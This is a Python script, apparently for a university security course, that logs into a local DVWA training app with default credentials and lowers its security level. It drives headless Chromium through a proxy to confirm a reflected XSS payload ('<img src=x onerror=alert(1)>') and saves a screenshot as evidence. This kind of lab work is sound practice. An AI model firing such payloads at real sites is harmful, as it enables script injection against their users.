import base64, json, os, secrets, socket, struct, subprocess, time, urllib.request
from pathlib import Path
import requests

base='http://127.0.0.1:18081'
proxy='http://127.0.0.1:8080'
s=requests.Session(); s.trust_env=False; s.proxies={'http':proxy,'https':proxy}
r=s.get(base+'/login.php',timeout=15)
import re
m=re.search(r'name=[\'"]user_token[\'"]\s+value=[\'"]([^\'"]+)',r.text)
r=s.post(base+'/login.php',data={'username':'admin','password':'password','Login':'Login','user_token':m.group(1) if m else ''},timeout=15)
r.raise_for_status()
s.get(base+'/security.php',params={'security':'low','seclev_submit':'Submit'},timeout=15).raise_for_status()
phpsessid=s.cookies.get('PHPSESSID'); security=s.cookies.get('security')
assert phpsessid and security=='low', 'DVWA session/security low missing'
port='19430'; profile='/tmp/dvwa-xss-browser-cdp'
proc=subprocess.Popen(['chromium','--headless','--no-sandbox','--disable-gpu','--disable-dev-shm-usage','--window-size=1280,900','--user-data-dir='+profile,'--remote-debugging-port='+port,'--remote-debugging-address=127.0.0.1','--remote-allow-origins=*','--proxy-server='+proxy,'--proxy-bypass-list=<-loopback>','about:blank'],stdout=open('/tmp/codex-dvwa-chromium.log','w'),stderr=subprocess.STDOUT)
try:
    target=None
    for _ in range(100):
        if proc.poll() is not None: raise RuntimeError('Chromium exited; inspect /tmp/codex-dvwa-chromium.log')
        try:
            create=urllib.request.Request('http://127.0.0.1:'+port+'/json/new?about:blank',method='PUT')
            target=json.load(urllib.request.urlopen(create,timeout=1))
            if target.get('webSocketDebuggerUrl'): break
        except Exception: time.sleep(.2)
    if not target or not target.get('webSocketDebuggerUrl'): raise RuntimeError('Could not create a fresh CDP page target')
    ws=target['webSocketDebuggerUrl']; u=urllib.parse.urlsplit(ws)
    sock=socket.create_connection((u.hostname,u.port),timeout=10)
    key=base64.b64encode(secrets.token_bytes(16)).decode()
    ws_path=u.path+('?'+u.query if u.query else '')
    req=(f'GET {ws_path} HTTP/1.1\r\nHost: {u.netloc}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\nOrigin: http://localhost\r\n\r\n').encode()
    sock.sendall(req); response=b''
    while b'\r\n\r\n' not in response: response+=sock.recv(4096)
    if b'101 ' not in response: raise RuntimeError('CDP websocket handshake failed: '+response[:200].decode(errors='replace'))
    buf=response.split(b'\r\n\r\n',1)[1]; sock.settimeout(.5); seq=0; event_messages=[]; status_info=[None]
    def send_frame(obj):
        raw=json.dumps(obj,separators=(',',':')).encode(); mask=secrets.token_bytes(4); n=len(raw)
        if n<126: head=bytes([0x81,0x80|n])
        elif n<65536: head=bytes([0x81,0x80|126])+struct.pack('!H',n)
        else: head=bytes([0x81,0x80|127])+struct.pack('!Q',n)
        raw=bytes(b ^ mask[i%4] for i,b in enumerate(raw)); sock.sendall(head+mask+raw)
    def next_message(deadline):
        nonlocal_dummy=None
        global buf
        while time.time()<deadline:
            if len(buf)<2:
                try: buf+=sock.recv(65536)
                except socket.timeout: continue
                if not buf: continue
            b0,b1=buf[0],buf[1]; n=b1&127; off=2
            if n==126:
                while len(buf)<4:
                    try: buf+=sock.recv(65536)
                    except socket.timeout: pass
                n=struct.unpack('!H',buf[2:4])[0]; off=4
            elif n==127:
                while len(buf)<10:
                    try: buf+=sock.recv(65536)
                    except socket.timeout: pass
                n=struct.unpack('!Q',buf[2:10])[0]; off=10
            mask=bool(b1&128)
            if mask:
                while len(buf)<off+4+n:
                    try: buf+=sock.recv(65536)
                    except socket.timeout: pass
                msk=buf[off:off+4]; off+=4
            else: msk=None
            while len(buf)<off+n:
                try: buf+=sock.recv(65536)
                except socket.timeout: pass
            payload=buf[off:off+n]; buf=buf[off+n:]
            if msk: payload=bytes(b ^ msk[i%4] for i,b in enumerate(payload))
            if b0&15==8: return None
            if b0&15==9: continue
            if b0&15==1:
                try: return json.loads(payload)
                except Exception: continue
        return None
    def command(method,params=None,wait=20):
        nonlocal_dummy=None
        global seq
        seq+=1; ident=seq; send_frame({'id':ident,'method':method,'params':params or {}}); deadline=time.time()+wait
        while time.time()<deadline:
            msg=next_message(deadline)
            if not msg: continue
            if msg.get('method')=='Page.javascriptDialogOpening':
                event_messages.append(msg['params'].get('message',''))
                send_frame({'id':seq+1,'method':'Page.handleJavaScriptDialog','params':{'accept':True}})
                seq+=1
            elif msg.get('method')=='Network.responseReceived' and msg.get('params',{}).get('response',{}).get('url','').split('?',1)[0].rstrip('/')==base+'/vulnerabilities/xss_r':
                status_info[0]=msg['params']['response'].get('status')
            if msg.get('id')==ident: return msg
        return None
    command('Page.enable'); command('Runtime.enable'); command('Network.enable')
    command('Network.setCookie',{'name':'PHPSESSID','value':phpsessid,'domain':'127.0.0.1','path':'/','httpOnly':True})
    command('Network.setCookie',{'name':'security','value':'low','domain':'127.0.0.1','path':'/'})
    url=base+'/vulnerabilities/xss_r/?name=%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&Submit=Submit'
    command('Page.navigate',{'url':url})
    deadline=time.time()+15
    while time.time()<deadline and not event_messages:
        msg=next_message(deadline)
        if msg and msg.get('method')=='Page.javascriptDialogOpening':
            event_messages.append(msg['params'].get('message',''))
            send_frame({'id':999,'method':'Page.handleJavaScriptDialog','params':{'accept':True}})
        elif msg and msg.get('method')=='Network.responseReceived' and msg.get('params',{}).get('response',{}).get('url','').split('?',1)[0].rstrip('/')==base+'/vulnerabilities/xss_r':
            status_info[0]=msg['params']['response'].get('status')
    shot=command('Page.captureScreenshot',{'format':'png','captureBeyondViewport':False},wait=15)
    if shot and 'result' in shot and 'data' in shot['result']:
        Path('/home/pera/facul/seguranca/durp-DVWA/prints/08-xss-alert-browser.png').write_bytes(base64.b64decode(shot['result']['data']))
    else: raise RuntimeError('Screenshot failed: '+str(shot)[:300])
    Path('/home/pera/facul/seguranca/durp-DVWA/evidencias/xss-browser.txt').write_text(f'URL: {url}\nProxy: {proxy}\nHTTP status: {status_info[0]}\nJavaScript alert observed: {bool(event_messages)}\nAlert message: {event_messages[0] if event_messages else "(none)"}\n')
    print('Browser response status:',status_info[0])
    print('JavaScript alert observed:',bool(event_messages))
    print('Alert message:',event_messages[0] if event_messages else '(none)')
finally:
    proc.terminate()
    try: proc.wait(timeout=5)
    except subprocess.TimeoutExpired: proc.kill()
